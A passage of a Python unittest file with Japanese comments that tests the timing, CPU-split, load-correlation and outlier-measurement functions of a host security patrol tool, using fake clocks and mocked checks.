            out["by_verdict_after_key_aggregation"]["boundary"], 6)
        dup = out["duplicated_keys"][
            "R-ORINA-SECRET-PERMS|secret:aws-dir"]
        self.assertEqual(
            (dup["findings"], dup["runs_present"], dup["excess"],
             dup["max_per_run"]), (6, 3, 3, 2))
        # pending 件数は通知側で既にキー集約済みのため変わらず、
        # 膨らむのは repeats (巡回3回に対して6) だけ
        self.assertEqual(out["pending"]["pending"], 3)
        self.assertEqual(
            out["pending"]["pending_after_key_aggregation"], 3)
        self.assertEqual(out["pending"]["repeats_total"], 10)
        self.assertEqual(
            out["pending"]["duplicated_keys"][
                "R-ORINA-SECRET-PERMS|secret:aws-dir"],
            {"repeats": 6, "runs_present": 3, "excess_repeats": 3})

    def test_empty_unsafe_and_bad_gap(self):
        out = orina_patrol.measure_duplicate_excess([])
        self.assertEqual(out["runs"], 0)
        self.assertIsNone(out["inflation_ratio"])
        self.assertIsNone(out["excess_share"])
        self.assertIsNone(out["pending"])
        rows = [
            self._row("2026-12-11T01:00:00+09:00",
                      "R-ORINA-PUBLIC-PORT", "192.0.2.1 user@example"),
            self._row("2026-12-11T01:00:01+09:00",
                      "R-ORINA-PUBLIC-PORT", "192.0.2.1 user@example"),
        ]
        out = orina_patrol.measure_duplicate_excess(rows, [])
        self.assertEqual(list(out["duplicated_keys"]),
                         ["R-ORINA-PUBLIC-PORT|unknown-subject"])
        self.assertNotIn("192.0.2.1", json.dumps(out))
        self.assertEqual(out["pending"]["pending"], 0)
        for bad in (0, -1, True, 1.5, "300", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_duplicate_excess(
                    [], run_gap_seconds=bad)


class AptUpdatesStepMeasureTest(unittest.TestCase):
    def test_duration_cause_stability_and_errors(self):
        # 偽時計: 1回ごとに 10, 20, 30, 40ms かかる形にする
        ticks = iter([0.0, 0.010, 0.010, 0.030,
                      0.030, 0.060, 0.060, 0.100])
        calls = []

        def check():
            calls.append(1)
            if len(calls) == 3:
                raise RuntimeError("生の詳細は残さない")
            cause = ("lists-missing" if len(calls) < 3
                     else "lists-stale")
            return [orina_patrol.Finding(
                rule_id="R-ORINA-UPDATE-UNKNOWN", subject="local:apt",
                summary="要約文は集計へ持ち込まない", cause=cause)]

        out = orina_patrol.measure_apt_updates_step(
            4, check=check, clock=lambda: next(ticks))
        self.assertEqual(out["runs"], 4)
        self.assertEqual(out["duration"]["median_ms"], 25.0)
        self.assertEqual(
            (out["duration"]["min_ms"], out["duration"]["max_ms"]),
            (10.0, 40.0))
        # check 差し替え時はコマンド内訳を測っていない
        self.assertIsNone(out["apt_command"])
        self.assertIsNone(out["apt_command_share"])
        self.assertIsNone(out["overhead"])
        self.assertEqual(out["findings_per_run"], [1, 1, 0, 1])
        self.assertEqual(out["cause_counts"],
                         {"lists-missing": 2, "lists-stale": 1})
        self.assertEqual(out["errors"], {"RuntimeError": 1})
        self.assertEqual(out["transitions"]["identical"], 1)
        self.assertEqual(
            (out["transitions"]["new_total"],
             out["transitions"]["resolved_total"]), (1, 1))
        self.assertEqual(out["keys_in_every_run"], [])
        self.assertNotIn("要約文", json.dumps(out, ensure_ascii=False))
        self.assertNotIn("生の詳細", json.dumps(out, ensure_ascii=False))

    def test_unsafe_subject_and_bad_repeats(self):
        finding = orina_patrol.Finding(
            rule_id="R-ORINA-UPDATES-PENDING",
            subject="192.0.2.1 user@example", summary="x", count=3)
        out = orina_patrol.measure_apt_updates_step(
            2, check=lambda: [finding])
        self.assertEqual(
            out["keys_in_every_run"],
            ["R-ORINA-UPDATES-PENDING|unknown-subject|none"])
        self.assertEqual(out["transitions"]["identical"], 1)
        self.assertEqual(
            out["count_values"][
                "R-ORINA-UPDATES-PENDING|unknown-subject|none"],
            {"min": 3, "max": 3, "distinct": [3]})
        self.assertNotIn("192.0.2.1", json.dumps(out))
        for bad in (0, -1, True, 1.5, "30", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_apt_updates_step(bad)


class AptUpdatesCpuSplitMeasureTest(unittest.TestCase):
    def test_wall_self_children_residual_split(self):
        # 壁時計100/200/300ms、自CPU各10ms、子CPU 80/160/240ms。
        # 残りは10/30/50msで、壁のばらつきは子CPUに追随する形
        wall = iter([0.0, 0.100, 0.100, 0.300, 0.300, 0.600])
        self_cpu = iter([0.0, 0.010, 0.010, 0.020, 0.020, 0.030])
        children = iter([1.0, 1.080, 1.080, 1.240, 1.240, 1.480])
        finding = orina_patrol.Finding(
            rule_id="R-ORINA-UPDATE-UNKNOWN", subject="local:apt",
            summary="要約文は集計へ持ち込まない",
            cause="lists-missing")
        out = orina_patrol.measure_apt_updates_cpu_split(
            3, check=lambda: [finding],
            wall_clock=lambda: next(wall),
            self_cpu_clock=lambda: next(self_cpu),
            children_cpu_fn=lambda: next(children),
            load_fn=lambda: (4.0, 3.0, 2.0))
        self.assertEqual(out["split_runs"], 3)
        self.assertEqual(out["wall"]["median_ms"], 200.0)
        self.assertEqual(out["self_cpu"]["median_ms"], 10.0)
        self.assertEqual(out["children_cpu"]["median_ms"], 160.0)
        self.assertEqual(out["residual_wait"]["median_ms"], 30.0)
        self.assertEqual(out["share_of_wall_total"], {
            "self_cpu": 0.05, "children_cpu": 0.8,
            "residual_wait": 0.15})
        self.assertEqual(out["wall_correlation"]["children_cpu"], 1.0)
        self.assertEqual(
            out["dominant_component_counts"],
            {"self_cpu": 0, "children_cpu": 3, "residual_wait": 0})
        self.assertEqual(out["top_wall_runs"][0]["run"], 2)
        self.assertEqual(out["cause_counts"], {"lists-missing": 3})
        self.assertIsNone(out["apt_command_wall"])
        self.assertNotIn("要約文", json.dumps(out, ensure_ascii=False))

    def test_unreadable_children_and_bad_repeats(self):
        out = orina_patrol.measure_apt_updates_cpu_split(
            2, check=lambda: [],
            children_cpu_fn=lambda: None,
            load_fn=lambda: (1.0, 1.0, 1.0))
        self.assertEqual(out["split_runs"], 0)
        self.assertIsNone(out["children_cpu"])
        self.assertIsNone(out["residual_wait"])
        self.assertEqual(out["share_of_wall_total"], {
            "self_cpu": None, "children_cpu": None,
            "residual_wait": None})
        for bad in (0, -1, True, 1.5, "30", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_apt_updates_cpu_split(bad)


class PatrolLoadCorrelationMeasureTest(unittest.TestCase):
    def _payload(self, total_ms, step_ms):
        finding = orina_patrol.Finding(
            rule_id="R-ORINA-UPDATE-UNKNOWN", subject="local:apt",
            summary="要約文は集計へ持ち込まない",
            cause="lists-missing")
        return {
            "findings": [finding], "allow": 0, "boundary": 1,
            "deny": 0,
            "timing": {
                "steps": [{"step": "apt-updates",
                           "duration_ms": step_ms, "findings": 1,
                           "acquisition_failures": 0,
                           "unknown_by_cause": {"lists-missing": 1},
                           "error": "", "substeps": []}],
                "checks_ms": total_ms, "record_ms": 0.0,
                "total_ms": total_ms, "acquisition_failures": 0,
                "failures_by_step": {},
                "unknown_by_cause": {"lists-missing": 1},
                "slowest_step": "apt-updates",
            },
        }

    def test_linear_load_explains_all_variance(self):
        # 合計 = 50 + 10 * load1 の完全な直線。負荷の読みは
        # 各回の前後で呼ばれるため、同じ値を2回ずつ返す
        load_values = [1.0, 2.0, 4.0, 3.0, 5.0]
        samples = iter([v for v in load_values for _ in range(2)])
        totals = iter([50.0 + 10.0 * v for v in load_values])
        out = orina_patrol.measure_patrol_load_correlation(
            5,
            patrol_fn=lambda: self._payload(
                total := next(totals), total - 10.0),
            load_fn=lambda: (next(samples), 2.0, 1.0))
        self.assertEqual(out["runs"], 5)
        self.assertFalse(out["record"])
        corr = out["load1_correlation"]
        self.assertEqual(
            (corr["pearson_r"], corr["spearman_rho"],
             corr["r_squared"]), (1.0, 1.0, 1.0))
        self.assertEqual(
            (corr["slope_ms_per_load"], corr["intercept_ms"]),
            (10.0, 50.0))
        # 定数の5分・15分負荷では相関は定義できず None (0でない)
        self.assertIsNone(out["load5_correlation"]["pearson_r"])
        self.assertIsNone(out["load5_correlation"]["r_squared"])
        self.assertEqual(
            out["steps"]["apt-updates"]["load1_correlation"]
            ["r_squared"], 1.0)
        self.assertEqual(out["findings"]["per_run"], [1] * 5)
        self.assertEqual(
            out["findings"]["transitions_identical"], 4)
        self.assertNotIn("要約文", json.dumps(out, ensure_ascii=False))

    def test_constant_total_and_bad_arguments(self):
        out = orina_patrol.measure_patrol_load_correlation(
            3, patrol_fn=lambda: self._payload(100.0, 90.0),
            load_fn=lambda: (1.0, 1.0, 1.0))
        # 負荷も所要時間も定数なら相関も傾向除去後も None
        self.assertIsNone(out["load1_correlation"]["pearson_r"])
        self.assertIsNone(
            out["load1_correlation"]["detrended_pearson_r"])
        self.assertEqual(out["load1_before"]["cv"], 0.0)
        for bad in (0, -1, True, 1.5, "30", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_patrol_load_correlation(
                    bad, patrol_fn=lambda: self._payload(1.0, 1.0))
        # 巡回先が指定されなければ実巡回へ進まず止まる
        with self.assertRaises(ValueError):
            orina_patrol.measure_patrol_load_correlation(3)


class PatrolCpuSplitMeasureTest(unittest.TestCase):
    def _payload(self, wall_ms, cpu_ms):
        finding = orina_patrol.Finding(
            rule_id="R-ORINA-UPDATE-UNKNOWN", subject="local:apt",
            summary="要約文は集計へ持ち込まない",
            cause="lists-missing")
        off_ms = None if cpu_ms is None else wall_ms - cpu_ms
        return {
            "findings": [finding], "allow": 0, "boundary": 1,
            "deny": 0,
            "timing": {
                "steps": [{"step": "apt-updates",
                           "duration_ms": wall_ms, "cpu_ms": cpu_ms,
                           "self_cpu_ms": 1.0,
                           "children_cpu_ms": (
                               None if cpu_ms is None
                               else cpu_ms - 1.0),
                           "off_cpu_ms": off_ms, "findings": 1,
                           "acquisition_failures": 0,
                           "unknown_by_cause": {"lists-missing": 1},
                           "error": "", "substeps": []}],
                "checks_ms": wall_ms, "record_ms": 0.0,
                "total_ms": wall_ms, "acquisition_failures": 0,
                "failures_by_step": {},
                "unknown_by_cause": {"lists-missing": 1},
                "slowest_step": "apt-updates",
            },
        }

    def test_off_cpu_variance_decomposition(self):
        # CPUは50ms一定、off-CPUだけ10/30/50/70msと動く形。
        # 壁の分散は全てoff-CPU側で、共分散項は0になる
        payloads = iter([self._payload(w, 50.0)
                         for w in (60.0, 80.0, 100.0, 120.0)])
        out = orina_patrol.measure_patrol_cpu_split(
            4, patrol_fn=lambda: next(payloads),
            load_fn=lambda: (4.0, 3.0, 2.0))
        self.assertEqual(out["split_runs"], 4)
        self.assertFalse(out["record"])
        self.assertEqual(out["steps_wall"]["median_ms"], 90.0)
        self.assertEqual(out["cpu"]["median_ms"], 50.0)
        self.assertEqual(out["off_cpu"]["median_ms"], 40.0)
        decomp = out["variance_decomposition"]
        self.assertEqual(decomp["cpu_variance_ratio"], 0.0)
        self.assertEqual(decomp["off_cpu_variance_ratio"], 1.0)
        self.assertEqual(decomp["covariance_term_ratio"], 0.0)
        self.assertEqual(out["wall_correlation"]["off_cpu"], 1.0)
        self.assertIsNone(out["wall_correlation"]["cpu"])
        self.assertEqual(out["share_of_wall_total"]["off_cpu"],
                         round(160.0 / 360.0, 3))
        self.assertEqual(out["off_cpu_dominant_runs"], 1)
        step = out["steps"]["apt-updates"]
        self.assertEqual(step["split_runs"], 4)
        self.assertEqual(step["children_cpu"]["median_ms"], 49.0)
        self.assertNotIn("要約文", json.dumps(out, ensure_ascii=False))

    def test_unreadable_cpu_and_bad_arguments(self):
        payloads = iter([self._payload(100.0, None)] * 3)
        out = orina_patrol.measure_patrol_cpu_split(
            3, patrol_fn=lambda: next(payloads),
            load_fn=lambda: (1.0, 1.0, 1.0))
        self.assertEqual(out["split_runs"], 0)
        self.assertIsNone(out["variance_decomposition"])
        self.assertEqual(out["share_of_wall_total"],
                         {"cpu": None, "off_cpu": None})
        self.assertIsNone(out["steps"]["apt-updates"]["cpu"])
        for bad in (0, -1, True, 1.5, "30", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_patrol_cpu_split(
                    bad, patrol_fn=lambda: self._payload(1.0, 1.0))
        with self.assertRaises(ValueError):
            orina_patrol.measure_patrol_cpu_split(3)

    def test_patrol_step_timing_carries_cpu(self):
        # 壁時計10ms・自CPU2ms・子CPU5msのステップ1件だけの形
        quiet = mock.Mock(return_value=[])
        wall = iter([0.0, 0.0, 0.010] + [0.010] * 199)
        cpu = iter([0.0, 0.002] + [0.002] * 196)
        children = iter([1.0, 1.005] + [1.005] * 196)
        with tempfile.TemporaryDirectory() as tmp, mock.patch.multiple(
                orina_patrol, check_listening=quiet,
                check_local_sshd=quiet, check_apt_updates=quiet,
                check_ledger=quiet, check_baseline=quiet,
                check_authorized_keys=quiet, check_user_units=quiet,
                check_crontab=quiet, check_shell_rc=quiet,
                check_autostart=quiet,
                check_git_config=quiet,
                check_environment_d=quiet,
                check_dbus_services=quiet,
                check_desktop_entries=quiet,
                check_python_startup=quiet,
                check_native_messaging=quiet,
                check_fish_startup=quiet,
                check_editor_startup=quiet,
                check_terminal_startup=quiet,
                check_session_startup=quiet,
                check_systemd_generators=quiet,
                check_ld_preload=quiet,
                check_ssh_config=quiet,
                check_gradle_init=quiet,
                check_credential_exec=quiet,
                check_gnupg_config=quiet,
                check_ssh_host_trust=quiet,
                check_http_client_config=quiet,
                check_browser_extensions=quiet,
                check_ide_extensions=quiet,
                check_mcp_servers=quiet,
                check_agent_hooks=quiet,
                check_agent_permissions=quiet,
                check_agent_instructions=quiet,
                check_dev_autoexec=quiet,
                check_kubeconfig_trust=quiet,
                check_helm_repos=quiet,
                check_terraform_config=quiet,
                check_ansible_config=quiet,
                check_vagrant_config=quiet,
                check_packer_plugins=quiet,
                check_package_config=quiet,
                check_alt_shell_startup=quiet,
                check_windows_autostart=quiet,
                check_windows_tasks=quiet,
                check_windows_services=quiet):
            result = orina_patrol.patrol(
                ledger_path=os.path.join(tmp, "ledger.jsonl"),
                baseline_path=os.path.join(tmp, "base.json"),
                check_secrets=False, record=False,
                clock=lambda: next(wall),
                cpu_clock=lambda: next(cpu),
                children_cpu_fn=lambda: next(children))
        first = result["timing"]["steps"][0]
        self.assertEqual(
            (first["duration_ms"], first["cpu_ms"],
             first["self_cpu_ms"], first["children_cpu_ms"],
             first["off_cpu_ms"]), (10.0, 7.0, 2.0, 5.0, 3.0))
        self.assertEqual(result["timing"]["steps_cpu_ms"], 7.0)
        self.assertEqual(result["timing"]["steps_off_cpu_ms"], 3.0)


class FastStepOutliersMeasureTest(unittest.TestCase):
    def test_wall_cpu_split_joint_and_switches(self):
        # 偽時計 (ms)。baseline は2回目に壁時計だけ12msへ伸び
        # (実行待ち)、secret-permissions は3回目にCPU時間ごと
        # 11msへ伸びる (ステップ固有の仕事) 形にする
        now = {"wall": 0.0, "cpu": 0.0}
        script = {
            "baseline": [(0.2, 0.2), (12.0, 0.3),
                         (0.2, 0.2), (0.2, 0.2)],
            "secret-permissions": [(0.2, 0.2), (0.2, 0.2),
                                   (11.0, 10.5), (0.2, 0.2)],
            "noop-control": [(0.01, 0.01)] * 4,
        }
        calls = {name: 0 for name in script}

        def make_check(name, findings):
            def check():
                wall_ms, cpu_ms = script[name][calls[name]]
                calls[name] += 1
                now["wall"] += wall_ms / 1000
                now["cpu"] += cpu_ms / 1000
                return findings
            return check

        finding = orina_patrol.Finding(
            rule_id="R-ORINA-SECRET-PERMS", subject="secret:aws-dir",
            summary="要約文は集計へ持ち込まない")
        switches = iter([(0, 0), (1, 0), (1, 0), (1, 2),
                         (1, 2), (2, 2), (2, 2), (2, 3)])
        loads = iter([(2.0, 0.0, 0.0), (3.0, 0.0, 0.0)])
        pauses = []
        out = orina_patrol.measure_fast_step_outliers(
            4,
            checks={
                "baseline": make_check("baseline", [finding]),
                "secret-permissions": make_check(
                    "secret-permissions", [finding, finding]),
                "noop-control": make_check("noop-control", []),
            },
            wall_clock=lambda: now["wall"],
            cpu_clock=lambda: now["cpu"],
            thresholds_ms=(1.0, 10.0),
            between_rounds=lambda: pauses.append(1),
            load_fn=lambda: next(loads),
            rusage_fn=lambda: next(switches))
        self.assertEqual(out["runs"], 4)
        self.assertEqual(out["primary_threshold_ms"], 10.0)
        self.assertEqual(out["pause_calls"], 3)
        self.assertEqual(len(pauses), 3)
        self.assertAlmostEqual(out["elapsed_ms"], 24.24, places=3)
        self.assertEqual(
            (out["load1_before"], out["load1_after"]), (2.0, 3.0))
        baseline = out["steps"]["baseline"]["outliers"][-1]
        self.assertEqual((baseline["count"], baseline["rate"]),
                         (1, 0.25))
        self.assertEqual(baseline["classes"]["off_cpu_dominated"], 1)
        self.assertEqual(baseline["classes"]["cpu_dominated"], 0)
        self.assertEqual(baseline["median_cpu_ms"], 0.3)
        self.assertEqual(baseline["median_off_cpu_ms"], 11.7)
        self.assertEqual(baseline["off_cpu_share"], 0.975)
        self.assertEqual(baseline["rounds"], [1])
        # 順序は回ごとに回るため2回目の baseline は位置2
        self.assertEqual(baseline["by_position"],
                         {"0": 0, "1": 0, "2": 1})
        secret = out["steps"]["secret-permissions"]["outliers"][-1]
        self.assertEqual(secret["classes"]["cpu_dominated"], 1)
        self.assertEqual(secret["classes"]["off_cpu_dominated"], 0)
        self.assertEqual(secret["median_cpu_ms"], 10.5)
        self.assertEqual(secret["off_cpu_share"], 0.045)
        self.assertEqual(secret["rounds"], [2])
        self.assertEqual(
            out["steps"]["noop-control"]["outliers"][-1]["count"], 0)
        self.assertEqual(
            out["steps"]["baseline"]["wall_percentiles_ms"]["p95"],
            12.0)
        self.assertEqual(
            out["steps"]["secret-permissions"]["findings_per_run"],
            [2, 2, 2, 2])
        pair = out["pairs"]["baseline|secret-permissions"]
        joint = pair["joint_outliers"][-1]
        self.assertEqual(
            (joint["both"], joint["first_only"],
             joint["second_only"], joint["neither"]), (0, 1, 1, 2))
        self.assertEqual(
            joint["expected_both_if_independent"], 0.25)
        switches_out = out["context_switches"]
        self.assertEqual(switches_out["involuntary_total"], 3)
        self.assertEqual(
            switches_out["primary_outlier_rounds"]
            ["rounds_with_involuntary"], 1)
        self.assertEqual(
            switches_out["non_outlier_rounds"]
            ["rounds_with_involuntary"], 1)
        self.assertNotIn("要約文", json.dumps(out, ensure_ascii=False))

    def test_errors_unmeasured_and_bad_arguments(self):
        def broken():
            raise RuntimeError("生の詳細は残さない")

        out = orina_patrol.measure_fast_step_outliers(
            2,
            checks={"baseline": broken,
                    "noop-control": lambda: None},
            thresholds_ms=(5.0,),
            load_fn=lambda: (_ for _ in ()).throw(OSError("x")),
            rusage_fn=lambda: None)
        self.assertEqual(out["steps"]["baseline"]["errors"],
                         {"RuntimeError": 2})
        self.assertEqual(
            out["steps"]["baseline"]["findings_per_run"], [0, 0])
        self.assertEqual(
            out["steps"]["noop-control"]["outliers"][0]["rate"], 0.0)
        self.assertIsNone(out["load1_before"])
        self.assertEqual(out["load_errors"], {"OSError": 2})
        self.assertEqual(out["context_switches"]["rounds_measured"], 0)
        self.assertNotIn("生の詳細", json.dumps(out, ensure_ascii=False))
        for bad in (0, -1, True, 1.5, "100", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_fast_step_outliers(
                    bad, checks={"noop-control": lambda: []})
        for bad in ((), (0.0,), (-1.0,), ("10",), (True,),
                    (float("nan"),), (float("inf"),), None, 10.0):
            with self.assertRaises(ValueError):
                orina_patrol.measure_fast_step_outliers(
                    1, checks={"noop-control": lambda: []},
                    thresholds_ms=bad)
        for bad_checks in ({}, {"Bad Name": lambda: []},
                           {"noop-control": 1}, []):
            with self.assertRaises(ValueError):
                orina_patrol.measure_fast_step_outliers(
                    1, checks=bad_checks)
        # 測定先が指定されなければ実ステップへ進まず止まる
        with self.assertRaises(ValueError):
            orina_patrol.measure_fast_step_outliers(1)



class ListeningSshdOutliersMeasureTest(unittest.TestCase):
    def test_component_remainder_and_cpu_split(self):
        # 偽時計 (ms)。listening は ss が支配的で2回目だけ壁55ms
        # (うち ss 55ms・子CPU 5ms・off-CPU 49.5ms)、local-sshd は
        # ファイル読み取りが支配的で3回目だけ壁11ms
        # (うち読み取り11ms・自CPU 0.5ms) 形にする
        now = {"wall": 0.0, "cpu": 0.0, "children": 0.0}
        ss_script = [(8.0, 0.5, 4.0), (55.0, 0.5, 5.0),
                     (8.0, 0.5, 4.0), (8.0, 0.5, 4.0)]
        read_script = [(0.1, 0.1), (0.1, 0.1),
                       (11.0, 0.5), (0.1, 0.1)]
        calls = {"ss": 0, "read": 0}

        def fake_run(cmd, timeout=30):
            self.assertEqual(cmd, ["ss", "-tuln"])
            wall_ms, cpu_ms, child_ms = ss_script[calls["ss"]]
            calls["ss"] += 1
            now["wall"] += wall_ms / 1000
            now["cpu"] += cpu_ms / 1000
            now["children"] += child_ms / 1000
            return 0, "LISTEN 0 4096 127.0.0.1:22 0.0.0.0:*\n"

        def fake_read(path):
            wall_ms, cpu_ms = read_script[calls["read"]]
            calls["read"] += 1
            now["wall"] += wall_ms / 1000
            now["cpu"] += cpu_ms / 1000
            return "PasswordAuthentication yes\n"

        loads = iter([(2.0, 0.0, 0.0), (3.0, 0.0, 0.0)])
        pauses = []
        out = orina_patrol.measure_listening_sshd_outliers(
            4, run=fake_run, read=fake_read,
            wall_clock=lambda: now["wall"],
            cpu_clock=lambda: now["cpu"],
            children_cpu_fn=lambda: now["children"],
            thresholds_ms={"listening": (10.0, 50.0),
                           "local-sshd": (1.0, 10.0)},
            between_rounds=lambda: pauses.append(1),
            load_fn=lambda: next(loads))
        self.assertEqual(out["runs"], 4)
        self.assertEqual(out["pause_calls"], 3)
        listening = out["steps"]["listening"]
        self.assertEqual(listening["component"], "ss_subprocess")
        self.assertEqual(listening["component_calls_per_run"], [1])
        self.assertEqual(listening["findings_per_run"], [0, 0, 0, 0])
        self.assertEqual(listening["wall"]["median_ms"], 8.0)
        self.assertEqual(listening["wall"]["max_ms"], 55.0)
        self.assertEqual(
            listening["component_duration"]["max_ms"], 55.0)
        self.assertEqual(listening["remainder"]["max_ms"], 0.0)
        self.assertEqual(listening["children_cpu"]["max_ms"], 5.0)
        self.assertEqual(listening["off_cpu"]["max_ms"], 49.5)
        self.assertGreater(
            listening["component_share_of_wall"]["total"], 0.8)
        outlier = listening["outliers"][-1]
        self.assertEqual((outlier["count"], outlier["rate"]),
                         (1, 0.25))
        self.assertEqual(
            outlier["classes"]["component_dominated"], 1)
        self.assertEqual(outlier["off_cpu_dominated"], 1)
        self.assertEqual(outlier["rounds"], [1])
        decomp = listening["variance_decomposition"][
            "component_vs_remainder"]
        self.assertGreater(decomp["first_variance_ratio"], 0.9)
        sshd = out["steps"]["local-sshd"]
        self.assertEqual(sshd["component"], "file_read")
        self.assertEqual(sshd["findings_per_run"], [1, 1, 1, 1])
        self.assertEqual(sshd["rule_counts"],
                         {"R-ORINA-SSH-PASSWORD": 4})
        self.assertEqual(sshd["wall"]["max_ms"], 11.0)
        self.assertEqual(
            sshd["component_duration"]["max_ms"], 11.0)
        sshd_outlier = sshd["outliers"][-1]
        self.assertEqual(sshd_outlier["count"], 1)
        self.assertEqual(
            sshd_outlier["classes"]["component_dominated"], 1)
        self.assertEqual(sshd_outlier["rounds"], [2])
        # 設定値・ポート等の生値は集計へ持ち込まない
        dumped = json.dumps(out, ensure_ascii=False)
        self.assertNotIn("PasswordAuthentication", dumped)
        self.assertNotIn("127.0.0.1", dumped)

    def test_errors_unmeasured_children_and_bad_arguments(self):
        def broken_run(cmd, timeout=30):
            raise RuntimeError("生の詳細は残さない")

        out = orina_patrol.measure_listening_sshd_outliers(
            2, run=broken_run, read=lambda path: None,
            children_cpu_fn=lambda: None,
            load_fn=lambda: (_ for _ in ()).throw(OSError("x")))
        listening = out["steps"]["listening"]
        self.assertEqual(listening["errors"], {"RuntimeError": 2})
        self.assertEqual(listening["children_cpu_measured"], 0)
        self.assertIsNone(listening["children_cpu"])
        self.assertIsNone(listening["off_cpu"])
        self.assertEqual(
            out["steps"]["local-sshd"]["findings_per_run"], [0, 0])
        self.assertIsNone(out["load1_before"])
        self.assertEqual(out["load_errors"], {"OSError": 2})
        self.assertNotIn(
            "生の詳細", json.dumps(out, ensure_ascii=False))
        for bad in (0, -1, True, 1.5, "100", None):
            with self.assertRaises(ValueError):
                orina_patrol.measure_listening_sshd_outliers(bad)
        for bad in ({"listening": (10.0,)},
                    {"listening": (), "local-sshd": (1.0,)},
                    {"listening": (0.0,), "local-sshd": (1.0,)},
                    {"listening": ("10",), "local-sshd": (1.0,)},
                    {"listening": (True,), "local-sshd": (1.0,)},
                    {"listening": (float("nan"),),
                     "local-sshd": (1.0,)},
                    {"listening": (float("inf"),),
                     "local-sshd": (1.0,)},
                    None.__class__ and "bad"):
            with self.assertRaises(ValueError):
                orina_patrol.measure_listening_sshd_outliers(
                    1, thresholds_ms=bad)
        with self.assertRaises(ValueError):
            orina_patrol.measure_listening_sshd_outliers(
                1, run=1)
        with self.assertRaises(ValueError):
            orina_patrol.measure_listening_sshd_outliers(
                1, read=1)
        with self.assertRaises(ValueError):
            orina_patrol.measure_listening_sshd_outliers(
                1, config_paths=())

    def test_default_read_does_not_hang_on_fifo(self):
        # 既定読み (read=None) が素の open だと、設定先が FIFO の
        # とき書き手待ちで計測が戻らない。ガード付き読みなら即
        # 「確認できない」所見1件になり、通常ファイルと欠落は
        # 従来どおり読める / 所見なしになる
        if not hasattr(os, "mkfifo"):
            self.skipTest("mkfifo が無い")
        with tempfile.TemporaryDirectory() as tmp:
            fifo = os.path.join(tmp, "sshd_config_fifo")
            os.mkfifo(fifo)
            normal = os.path.join(tmp, "sshd_config")
            with open(normal, "w", encoding="utf-8") as handle:
                handle.write("PasswordAuthentication yes\n")
            missing = os.path.join(tmp, "missing")
            for path, rules in (
                    (fifo, {"R-ORINA-SSH-UNKNOWN": 1}),
                    (normal, {"R-ORINA-SSH-PASSWORD": 1}),
                    (missing, {})):
                out = orina_patrol.measure_listening_sshd_outliers(
                    1, run=lambda cmd, timeout=30: (0, ""),
                    config_paths=(path,),
                    load_fn=lambda: (0.0, 0.0, 0.0))
                sshd = out["steps"]["local-sshd"]
                self.assertEqual(sshd["rule_counts"], rules)
                self.assertEqual(sshd["errors"], {})


class SyntheticLedgerWriteTest(unittest.TestCase):
    @unittest.skipUnless(hasattr(os, "mkfifo"), "mkfifo が無い")
    def test_fifo_and_device_do_not_block(self):
        # 書き先が FIFO・デバイスへ差し替わっても読み手待ちで
        # 固まらず、通常ファイルへは従来どおり書ける
        with tempfile.TemporaryDirectory() as tmp:
            fifo = os.path.join(tmp, "fifo.jsonl")
            os.mkfifo(fifo)
            with self.assertRaises(OSError):
                orina_patrol._write_synthetic_ledger(fifo, 3)
            with self.assertRaises(ValueError):
                orina_patrol._write_synthetic_ledger("/dev/null", 3)
            path = os.path.join(tmp, "synthetic.jsonl")
            orina_patrol._write_synthetic_ledger(path, 3)
            payload = ledger.verify(path)
            self.assertTrue(payload["ok"])
            self.assertEqual(payload["rows"], 3)

    @unittest.skipUnless(hasattr(os, "mkfifo"), "mkfifo が無い")
    def test_case_blob_fifo_and_device_do_not_block(self):
        # 改変ケースの書き先が FIFO・デバイスへ差し替わっても
        # 読み手待ちで固まらず、通常ファイルへは従来どおり書ける
        with tempfile.TemporaryDirectory() as tmp:
            fifo = os.path.join(tmp, "case.jsonl")
            os.mkfifo(fifo)
            with self.assertRaises(OSError):
                orina_patrol._write_bytes_no_block(fifo, b"x\n")
            with self.assertRaises(ValueError):
                orina_patrol._write_bytes_no_block("/dev/null", b"x\n")
            path = os.path.join(tmp, "case2.jsonl")
            orina_patrol._write_bytes_no_block(path, b"x\n")
            with open(path, "rb") as handle:
                self.assertEqual(handle.read(), b"x\n")

    @unittest.skipUnless(hasattr(os, "mkfifo"), "mkfifo が無い")
    def test_synthetic_read_fifo_and_device_do_not_block(self):
        # 合成台帳の読み先が FIFO・デバイスへ差し替わっても
        # 書き手待ちで固まらず、通常ファイルは従来どおり読める
        with tempfile.TemporaryDirectory() as tmp:
            fifo = os.path.join(tmp, "synthetic.jsonl")
            os.mkfifo(fifo)
            with self.assertRaises(ValueError):
                orina_patrol._read_bytes_no_block(fifo)
            with self.assertRaises(ValueError):
                orina_patrol._read_bytes_no_block("/dev/null")
            path = os.path.join(tmp, "synthetic2.jsonl")
            orina_patrol._write_synthetic_ledger(path, 3)
            lines = orina_patrol._read_bytes_no_block(
                path).split(b"\n")[:-1]
            self.assertEqual(len(lines), 3)


class LedgerVerifyCpuSplitTest(unittest.TestCase):
    def test_cpu_off_split_and_slope_breakdown(self):
        # 偽時計。壁 = 1 + 0.2ms/行、CPU = 0.8 + 0.15ms/行 とし、
        # 現行10行の3回目だけ壁へ待ち40msを足す。平均ベースの
        # 傾きは壁0.2 = CPU0.15 + off-CPU0.05 に厳密に割れるはず
        now = {"wall": 0.0, "cpu": 0.0}
        calls = {"primary": 0}

        def fake_check(path):
            name = os.path.basename(path)
            if name.startswith("synthetic-"):
                rows = int(name[len("synthetic-"):-len(".jsonl")])
                extra_wait = 0.0
            else:
                rows = 10
                calls["primary"] += 1
                extra_wait = 40.0 if calls["primary"] == 3 else 0.0
            now["wall"] += (1.0 + 0.2 * rows + extra_wait) / 1000
            now["cpu"] += (0.8 + 0.15 * rows) / 1000
            return []

        with tempfile.TemporaryDirectory() as tmp:
            ledger_path = os.path.join(tmp, "ledger.jsonl")
            orina_patrol._write_synthetic_ledger(ledger_path, 10)
            loads = iter([(2.0, 0.0, 0.0), (3.0, 0.0, 0.0)])
            pauses = []
            out = orina_patrol.measure_ledger_verify_cpu_split(
                4, ledger_path=ledger_path,
                scaling_sizes=(0, 10, 20), scaling_repeats=2,
                check=fake_check,
                wall_clock=lambda: now["wall"],
                cpu_clock=lambda: now["cpu"],
                thresholds_ms=(10.0, 50.0),
                between_rounds=lambda: pauses.append(1),
